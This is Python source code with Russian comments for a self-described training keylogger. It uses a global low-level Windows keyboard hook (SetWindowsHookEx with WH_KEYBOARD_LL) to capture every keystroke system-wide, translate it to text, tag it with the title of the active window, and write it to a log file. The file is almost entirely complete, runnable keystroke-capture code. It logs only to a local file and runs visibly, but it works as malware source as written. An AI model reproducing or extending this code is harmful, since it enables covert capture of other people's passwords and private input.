"""
Учебный кейлоггер — низкоуровневый перехват клавиатуры через WinAPI (WH_KEYBOARD_LL)
======================================================================================

Техника  : SetWindowsHookEx
Платформа: Windows 10/11 (ctypes + user32.dll)

Как это работает (кратко):
  1. SetWindowsHookExW устанавливает глобальный низкоуровневый перехватчик клавиатуры.
  2. При каждом нажатии клавиши Windows вызывает нашу функцию-колбэк
     (LowLevelKeyboardProc) через цикл обработки сообщений Win32.
  3. Внутри колбэка виртуальный код клавиши переводится в Unicode-символ
     с помощью GetKeyboardState + ToUnicode, отслеживается активное окно,
     и всё записывается в лог-файл.
  4. CallNextHookEx передаёт событие следующему обработчику в цепочке —
     нормальный ввод не прерывается.
  5. При завершении UnhookWindowsHookEx корректно удаляет перехватчик.

Запуск:
    python keylogger.py                    # лог в keylog_<метка_времени>.txt
    python keylogger.py -o output.txt      # задать файл вручную
    Ctrl+C для остановки.
"""

import argparse
import ctypes
import ctypes.wintypes as wintypes
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

# Проверка платформы
if sys.platform != "win32":
    sys.exit("[!] Скрипт работает только на Windows.")

# Дескрипторы DLL
user32 = ctypes.WinDLL("user32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

# Константы Win32
WH_KEYBOARD_LL = 13  # Тип хука для SetWindowsHookEx: низкоуровневая клавиатура
WM_KEYDOWN = 0x0100  # Событие: нажата обычная клавиша
WM_SYSKEYDOWN = 0x0104  # Событие: нажата системная клавиша (F10 или клавиша + Alt)
WM_QUIT = 0x0012  # Сообщение PostQuitMessage — завершает цикл сообщений
HC_ACTION = 0  # nCode: хук обязан обработать событие
PM_REMOVE = 0x0001  # Флаг PeekMessage: извлечь сообщение из очереди

# Виртуальные коды клавиш, не имеющих Unicode-представления.
# Полный список: https://learn.microsoft.com/en-us/windows/win32/inputdev/virtual-key-codes
SPECIAL_KEYS: dict[int, str] = {
    0x08: "[BACKSPACE]",
    0x09: "[TAB]",
    0x0D: "[ENTER]",
    0x10: "[SHIFT]",
    0x11: "[CTRL]",
    0x12: "[ALT]",
    0x13: "[PAUSE]",
    0x14: "[CAPSLOCK]",
    0x1B: "[ESC]",
    0x20: "[SPACE]",
    0x21: "[PGUP]",
    0x22: "[PGDN]",
    0x23: "[END]",
    0x24: "[HOME]",
    0x25: "[LEFT]",
    0x26: "[UP]",
    0x27: "[RIGHT]",
    0x28: "[DOWN]",
    0x2C: "[PRTSC]",
    0x2D: "[INS]",
    0x2E: "[DEL]",
    0x5B: "[LWIN]",
    0x5C: "[RWIN]",
    0x5D: "[MENU]",
    0x6F: "[NUM/]",
    0x6A: "[NUM*]",
    0x6D: "[NUM-]",
    0x6B: "[NUM+]",
    0x6C: "[NUMENTER]",
    0x90: "[NUMLOCK]",
    0x91: "[SCROLL]",
    **{0x70 + i: f"[F{i+1}]" for i in range(12)},  # F1–F12
}

# C-структуры


class KBDLLHOOKSTRUCT(ctypes.Structure):
    """
    Заполняется Windows и передаётся в колбэк через lParam.
    Содержит всю информацию о нажатой клавише.
    Документация: https://learn.microsoft.com/en-us/windows/win32/api/winuser/ns-winuser-kbdllhookstruct
    """

    _fields_ = [
        ("vkCode", wintypes.DWORD),  # Виртуальный код клавиши (VK_*)
        ("scanCode", wintypes.DWORD),  # Аппаратный скан-код
        ("flags", wintypes.DWORD),  # Флаги события (например, LLKHF_UP — отпускание)
        ("time", wintypes.DWORD),  # Временная метка в мс с момента запуска системы
        ("dwExtraInfo", ctypes.c_size_t),  # Дополнительная информация (ULONG_PTR)
    ]


class MSG(ctypes.Structure):
    """Стандартная структура Win32 MSG для цикла PeekMessage / DispatchMessage."""

    _fields_ = [
        ("hwnd", wintypes.HWND),
        ("message", wintypes.UINT),
        ("wParam", wintypes.WPARAM),
        ("lParam", wintypes.LPARAM),
        ("time", wintypes.DWORD),
        ("pt", wintypes.POINT),
    ]


# Тип C-функции для колбэка хука:
#   LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
HOOKPROC = ctypes.WINFUNCTYPE(
    ctypes.c_long,
    ctypes.c_int,
    wintypes.WPARAM,
    wintypes.LPARAM,
)

# Сигнатуры функций Win32 API
# Явное объявление argtypes/restype позволяет ctypes проверять типы аргументов
# и предотвращает трудноотлаживаемые краши.

user32.SetWindowsHookExW.restype = wintypes.HHOOK
user32.SetWindowsHookExW.argtypes = [
    ctypes.c_int,  # idHook      — WH_KEYBOARD_LL
    HOOKPROC,  # lpfn        — наш колбэк
    wintypes.HINSTANCE,  # hmod        — NULL для глобальных LL-хуков
    wintypes.DWORD,  # dwThreadId  — 0 = все потоки системы
]

user32.CallNextHookEx.restype = ctypes.c_long
user32.CallNextHookEx.argtypes = [
    wintypes.HHOOK,
    ctypes.c_int,
    wintypes.WPARAM,
    wintypes.LPARAM,
]

user32.UnhookWindowsHookEx.restype = wintypes.BOOL
user32.UnhookWindowsHookEx.argtypes = [wintypes.HHOOK]

user32.GetForegroundWindow.restype = wintypes.HWND
user32.GetForegroundWindow.argtypes = []

user32.GetWindowTextW.restype = ctypes.c_int
user32.GetWindowTextW.argtypes = [wintypes.HWND, wintypes.LPWSTR, ctypes.c_int]

# GetKeyboardState заполняет массив из 256 байт состоянием каждой виртуальной клавиши.
user32.GetKeyboardState.restype = wintypes.BOOL
user32.GetKeyboardState.argtypes = [ctypes.POINTER(ctypes.c_byte)]

# ToUnicode преобразует VK-код + состояние клавиатуры в один или несколько Unicode-символов.
user32.ToUnicode.restype = ctypes.c_int
user32.ToUnicode.argtypes = [
    wintypes.UINT,  # wVirtKey   — виртуальный код клавиши
    wintypes.UINT,  # wScanCode  — скан-код
    ctypes.POINTER(ctypes.c_byte),  # lpKeyState — массив состояния (256 байт)
    wintypes.LPWSTR,  # pwszBuff   — выходной буфер
    ctypes.c_int,  # cchBuff    — размер буфера
    wintypes.UINT,  # wFlags     — 0 = меню не активно
]

user32.PeekMessageW.restype = wintypes.BOOL
user32.PeekMessageW.argtypes = [
    ctypes.POINTER(MSG),
    wintypes.HWND,
    wintypes.UINT,
    wintypes.UINT,
    wintypes.UINT,
]

user32.TranslateMessage.restype = wintypes.BOOL
user32.TranslateMessage.argtypes = [ctypes.POINTER(MSG)]

user32.DispatchMessageW.restype = ctypes.c_long
user32.DispatchMessageW.argtypes = [ctypes.POINTER(MSG)]

# Класс кейлоггера


class Keylogger:
    """
    Устанавливает хук WH_KEYBOARD_LL, переводит события клавиш в текст,
    отслеживает активное окно и записывает всё в лог-файл.

    Архитектура:
      Колбэк WH_KEYBOARD_LL должен вызываться из потока с циклом сообщений Win32.
      Для этого запускается отдельный daemon-поток с PeekMessage-циклом,
      а основной поток остаётся свободным для обработки Ctrl+C.
    """

    def __init__(self, log_path: Path) -> None:
        self.log_path = log_path
        self._hook = None
        self._hook_cb = None  # Обязательно хранить ссылку — иначе GC удалит объект
        self._log_file = None
        self._last_window = ""
        self._running = threading.Event()

    # Вспомогательные методы

    def _get_active_window(self) -> str:
        """Возвращает заголовок окна, которое сейчас в фокусе."""
        hwnd = user32.GetForegroundWindow()
        buf = ctypes.create_unicode_buffer(256)
        user32.GetWindowTextW(hwnd, buf, 256)
        return buf.value or "<неизвестно>"

    def _vk_to_char(self, vk: int, scan: int) -> str:
        """
        Преобразует виртуальный код клавиши в Unicode-строку.

        Алгоритм:
          1. Проверяем таблицу SPECIAL_KEYS — не печатные клавиши возвращаем сразу.
          2. GetKeyboardState читает полное состояние модификаторов
             (Shift, CapsLock, AltGr и т.д.) — именно это делает ToUnicode точным.
          3. ToUnicode выполняет конвертацию VK + состояние → Unicode.
        """
        if vk in SPECIAL_KEYS:
            return SPECIAL_KEYS[vk]

        kb_state = (ctypes.c_byte * 256)()
        user32.GetKeyboardState(kb_state)

        buf = ctypes.create_unicode_buffer(8)
        count = user32.ToUnicode(vk, scan, kb_state, buf, len(buf), 0)

        if count == 1:
            return buf.value  # обычный печатный символ
        if count > 1:
            return buf.value  # мёртвая клавиша дала готовый символ
        # count == 0: нет перевода; count < 0: мёртвая клавиша накапливает состояние
        return f"[VK:{vk:#04x}]"

    def _write(self, text: str) -> None:
        """Записывает текст в лог-файл и сразу сбрасывает буфер на диск."""
        if self._log_file and not self._log_file.closed:
            self._log_file.write(text)
            self._log_file.flush()

    # Колбэк хука

    def _hook_proc(self, nCode: int, wParam: int, lParam: int) -> int:
        """
        LowLevelKeyboardProc — вызывается Windows при каждом событии клавиши,
        пока в этом потоке работает цикл сообщений.

        nCode == HC_ACTION  → нужно обработать событие.
        nCode < 0           → передать дальше без обработки.

        wParam: WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, WM_SYSKEYUP
        lParam: указатель на структуру KBDLLHOOKSTRUCT

        ВАЖНО: CallNextHookEx нужно вызывать всегда — иначе рвётся цепочка хуков
        и другие приложения перестают получать события клавиатуры.
        """
        if nCode == HC_ACTION and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
            kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents

            # Отслеживаем смену активного окна — пишем заголовок при изменении фокуса
            window = self._get_active_window()
            if window != self._last_window:
                ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                self._write(f"\n\n[{ts}] Окно: {window}\n")
                self._last_window = window

            char = self._vk_to_char(kb.vkCode, kb.scanCode)
            self._write(char)

        # Передаём событие следующему хуку в цепочке — ввод не блокируем
        return user32.CallNextHookEx(self._hook, nCode, wParam, lParam)

    # Цикл сообщений (работает в отдельном потоке)

    def _message_loop(self) -> None:
        """
        Win32 требует цикл сообщений в том же потоке, который установил хук
        WH_KEYBOARD_LL. Без него Windows автоматически удалит хук примерно
        через 200 мс и запишет предупреждение в журнал событий (Event ID 10002).

        Используем PeekMessage (неблокирующий) вместо GetMessage (блокирующий),
        чтобы можно было проверять флаг self._running и завершить поток по Ctrl+C.
        """
        # Хук устанавливается из этого же потока
        self._hook_cb = HOOKPROC(self._hook_proc)
        self._hook = user32.SetWindowsHookExW(WH_KEYBOARD_LL, self._hook_cb, None, 0)
        if not self._hook:
            err = ctypes.get_last_error()
            print(f"[!] SetWindowsHookExW завершился с ошибкой: {err}", file=sys.stderr)
            self._running.clear()
            return

        print(f"[*] Хук установлен (дескриптор: {self._hook})")

        msg = MSG()
        while self._running.is_set():
            # PeekMessage обрабатывает очередь сообщений (включая доставку хуков)
            # без блокировки. PM_REMOVE извлекает сообщение из очереди.
            if user32.PeekMessageW(ctypes.byref(msg), None, 0, 0, PM_REMOVE):
                if msg.message == WM_QUIT:
                    break
                user32.TranslateMessage(ctypes.byref(msg))
                user32.DispatchMessageW(ctypes.byref(msg))
            else:
                # Небольшая пауза, чтобы поток не грузил CPU на 100%.
                # 5 мс — хорошо укладываемся в таймаут ~200 мс Windows.
                time.sleep(0.005)

        # Удаляем хук перед завершением потока
        if self._hook:
            user32.UnhookWindowsHookEx(self._hook)
            self._hook = None
            print("[*] Хук удалён.")

    # Публичный интерфейс

    def start(self) -> None:
        """Открывает лог-файл, запускает поток с хуком и ждёт Ctrl+C."""
        self._log_file = open(self.log_path, "a", encoding="utf-8")
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self._write(f"=== Сессия начата: {ts} ===\n")
        print(f"[*] Запись нажатий в: {self.log_path.resolve()}")
        print("[*] Для остановки нажмите Ctrl+C.\n")

        self._running.set()
        thread = threading.Thread(target=self._message_loop, daemon=True)
        thread.start()

        try:
            thread.join()
        except KeyboardInterrupt:
            self.stop()
            thread.join(timeout=1.0)

    def stop(self) -> None:
        """Останавливает цикл сообщений и закрывает лог-файл."""
        self._running.clear()
        if self._log_file and not self._log_file.closed:
            ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            self._write(f"\n=== Сессия завершена: {ts} ===\n")
            self._log_file.close()
        print("\n[*] Лог сохранён.")


# Точка входа


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Учебный кейлоггер на WinAPI (WH_KEYBOARD_LL)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Только для образовательных и портфолио целей.",
    )
    parser.add_argument(
        "-o",
        "--output",
        default=f"keylog_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt",
        help="Путь к лог-файлу (по умолчанию: keylog_<метка_времени>.txt)",
    )
    args = parser.parse_args()

    Keylogger(Path(args.output)).start()


if __name__ == "__main__":
    main()
